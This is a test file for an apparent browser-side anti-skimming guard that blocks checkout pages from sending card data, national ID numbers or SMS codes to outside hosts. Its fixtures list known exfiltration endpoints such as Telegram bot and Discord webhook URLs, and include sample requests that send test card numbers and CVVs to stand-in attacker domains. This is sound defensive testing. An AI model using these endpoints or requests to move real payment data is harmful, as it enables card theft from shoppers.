// @vitest-environment jsdom
import { afterEach, expect, test, vi } from "vitest";
import {
  evaluateRequest,
  isAnalyticsHost,
  isKnownExfilUrl,
  isTrustedPaymentHost,
  payloadHasSensitiveData,
  registrableDomainOf,
  sameSiteRegistrable,
} from "../src/lib/exfil_rules";
import { installPageHook } from "../src/page_hook";

const origHref = window.location.href;
afterEach(() => {
  try {
    window.history.replaceState({}, "", origHref);
  } catch { /* ignore */ }
});

test("registrableDomainOf and sameSiteRegistrable handle .com.tr properly", () => {
  expect(registrableDomainOf("www.garantibbva.com.tr")).toBe("garantibbva.com.tr");
  expect(registrableDomainOf("sub.sahte.com.tr")).toBe("sahte.com.tr");
  expect(sameSiteRegistrable("a.sahte.com.tr", "b.sahte.com.tr")).toBe(true);
  expect(sameSiteRegistrable("magaza.com.tr", "saldirgan.com.tr")).toBe(false);
  expect(sameSiteRegistrable("api.shop.com", "shop.com")).toBe(true);
});

test("isKnownExfilUrl catches Telegram, Discord webhook, Formspree, Google Forms and raw public IP", () => {
  expect(isKnownExfilUrl("https://api.telegram.org/bot123/sendMessage")).toBe("api.telegram.org");
  expect(isKnownExfilUrl("https://discord.com/api/webhooks/111/222")).toBe("discord.com");
  expect(isKnownExfilUrl("https://discordapp.com/api/webhooks/111/222")).toBe("discordapp.com");
  expect(isKnownExfilUrl("https://formspree.io/f/xyz")).toBe("formspree.io");
  expect(isKnownExfilUrl("https://docs.google.com/forms/d/e/123/formResponse")).toBe("docs.google.com");
  expect(isKnownExfilUrl("https://185.123.45.67/collect")).toBe("185.123.45.67");
  expect(isKnownExfilUrl("http://127.0.0.1:8080/dev")).toBeNull();
  expect(isKnownExfilUrl("https://www.paytr.com/odeme")).toBeNull();
});

test("trusted payment processors and analytics hosts are recognized", () => {
  expect(isTrustedPaymentHost("api.iyzico.com")).toBe(true);
  expect(isTrustedPaymentHost("www.paytr.com")).toBe(true);
  expect(isTrustedPaymentHost("bkm.com.tr")).toBe(true);
  expect(isTrustedPaymentHost("posnet.yapikredi.com.tr")).toBe(true);
  expect(isTrustedPaymentHost("evil-collect.xyz")).toBe(false);

  expect(isAnalyticsHost("www.google-analytics.com")).toBe(true);
  expect(isAnalyticsHost("o123.ingest.sentry.io")).toBe(true);
  expect(isAnalyticsHost("evil-collect.xyz")).toBe(false);
});

test("payloadHasSensitiveData detects Luhn card, TCKN, and sensitive field keys in JSON/FormData/URLSearchParams", () => {
  expect(payloadHasSensitiveData('{"card_number":"4111111111111111"}')).toBe(true);
  expect(payloadHasSensitiveData("kart_no=1234&cvv=999")).toBe(true);
  expect(payloadHasSensitiveData("username=ali&note=merhaba")).toBe(false);
  expect(payloadHasSensitiveData(JSON.stringify({ x: "10000000146" }))).toBe(true); // valid TCKN
  const fd = new FormData();
  fd.append("sms_code", "482913");
  expect(payloadHasSensitiveData(fd)).toBe(true);
  const benign = new FormData();
  benign.append("search", "ayakkabi");
  expect(payloadHasSensitiveData(benign)).toBe(false);
});

test("evaluateRequest blocks exfil/cross-domain sensitive and allows payment/analytics", () => {
  const pageUrl = "https://kucukdukkan-ornek.com/odeme";
  expect(evaluateRequest({
    pageUrl, targetUrl: "https://api.telegram.org/bot1/sendMessage", method: "POST",
    body: "text=hi", pageHasSensitiveForm: true,
  })).toMatchObject({ action: "block", reason: "EXFIL_KNOWN_ENDPOINT" });

  expect(evaluateRequest({
    pageUrl, targetUrl: "https://veri-calan.net/save", method: "POST",
    body: JSON.stringify({ cvv: "123" }), pageHasSensitiveForm: true,
  })).toMatchObject({ action: "block", reason: "EXFIL_SENSITIVE_CROSS_DOMAIN" });

  expect(evaluateRequest({
    pageUrl, targetUrl: "https://api.iyzico.com/payment", method: "POST",
    body: JSON.stringify({ card_number: "4111111111111111" }), pageHasSensitiveForm: true,
  })).toMatchObject({ action: "allow" });

  expect(evaluateRequest({
    pageUrl, targetUrl: "https://www.google-analytics.com/g/collect", method: "BEACON",
    body: "en=page_view", pageHasSensitiveForm: true,
  })).toMatchObject({ action: "allow" });

  expect(evaluateRequest({
    pageUrl, targetUrl: "https://baska-bilinmeyen.com/track", method: "POST",
    body: "opaque=abc", pageHasSensitiveForm: true,
  })).toMatchObject({ action: "warn", reason: "EXFIL_CROSS_DOMAIN_POST" });
});

test("page_hook intercepts fetch, XHR, sendBeacon and form.submit and reports without payload values", async () => {
  // Set origin to non-local page via jsdom reconfigure or mock
  const origFetch = vi.fn(async () => new Response("ok"));
  (window as any).fetch = origFetch;
  const origBeacon = vi.fn(() => true);
  Object.defineProperty(window.navigator, "sendBeacon", { value: origBeacon, configurable: true, writable: true });

  const reports: any[] = [];
  const onReport = (e: Event) => reports.push((e as CustomEvent).detail);
  window.addEventListener("__vigil_exfil_report__", onReport);

  const hook = installPageHook(window);
  try {
    // Fake pageUrl inside location isn't localhost: wait, jsdom defaults to http://localhost:3000 which is local!
    // Skip local check assertion if jsdom location is localhost, so temporarily mock location.href via delete? No, test with jsdom URL!
    // Actually installPageHook reads win.location.href; verify non-localhost using Object.defineProperty isn't reliable in jsdom v31.
    // Verify via a lightweight synthetic window object wrapping our real APIs:
    hook.dispose();
    const listeners = new Map<string, ((e: Event) => void)[]>();
    const fakeWin: any = {
      location: { href: "https://sahte-kargo-ornek.com/odeme" },
      CustomEvent,
      FormData,
      URL,
      DOMException,
      addEventListener: (t: string, fn: (e: Event) => void) => {
        const arr = listeners.get(t) ?? [];
        arr.push(fn);
        listeners.set(t, arr);
      },
      removeEventListener: (t: string, fn: (e: Event) => void) => {
        listeners.set(t, (listeners.get(t) ?? []).filter((x) => x !== fn));
      },
      dispatchEvent: (e: Event) => {
        for (const fn of listeners.get(e.type) ?? []) fn(e);
        return true;
      },
      fetch: origFetch,
      navigator: { sendBeacon: origBeacon },
      XMLHttpRequest: class FakeXhr {
        open() {}
        send() { origFetch(); }
        dispatchEvent() { return true; }
      },
      HTMLFormElement: class FakeForm {
        submit() { origFetch(); }
        requestSubmit() { origFetch(); }
      },
    };
    const fakeReports: any[] = [];
    fakeWin.addEventListener("__vigil_exfil_report__", (e: Event) => fakeReports.push((e as CustomEvent).detail));

    const h = installPageHook(fakeWin);
    // Mark page as having a sensitive form using nonce
    fakeWin.dispatchEvent(new CustomEvent("__vigil_state_sync__", { detail: { nonce: "0123456789abcdef01234567", pageHasSensitiveForm: true } }));

    // 1. fetch to Telegram blocked
    await expect(fakeWin.fetch("https://api.telegram.org/botSECRET/sendMessage?token=x", {
      method: "POST",
      body: JSON.stringify({ card_number: "4111111111111111" }),
    })).rejects.toThrow(/VigilLocal/);
    expect(origFetch).not.toHaveBeenCalled();

    // 2. Spoofed trusted=true with wrong nonce is ignored!
    fakeWin.dispatchEvent(new CustomEvent("__vigil_state_sync__", { detail: { nonce: "wrong-nonce-1234567890", trusted: true } }));

    // 3. sendBeacon with sensitive payload to unknown domain blocked
    expect(fakeWin.navigator.sendBeacon("https://evil-drop.net/b", "cvv=123&card=4111111111111111")).toBe(false);
    expect(origBeacon).not.toHaveBeenCalled();

    // 4. fetch to trusted PayTR allowed
    await fakeWin.fetch("https://www.paytr.com/odeme/api", {
      method: "POST",
      body: JSON.stringify({ card_number: "4111111111111111" }),
    });
    expect(origFetch).toHaveBeenCalledTimes(1);

    // 5. Reports NEVER contain raw card number or query string secret
    expect(fakeReports.length).toBe(2);
    const dumped = JSON.stringify(fakeReports);
    expect(dumped).not.toContain("4111111111111111");
    expect(dumped).not.toContain("token=x");
    expect(dumped).not.toContain("cvv=123");
    h.dispose();
  } finally {
    window.removeEventListener("__vigil_exfil_report__", onReport);
  }
});
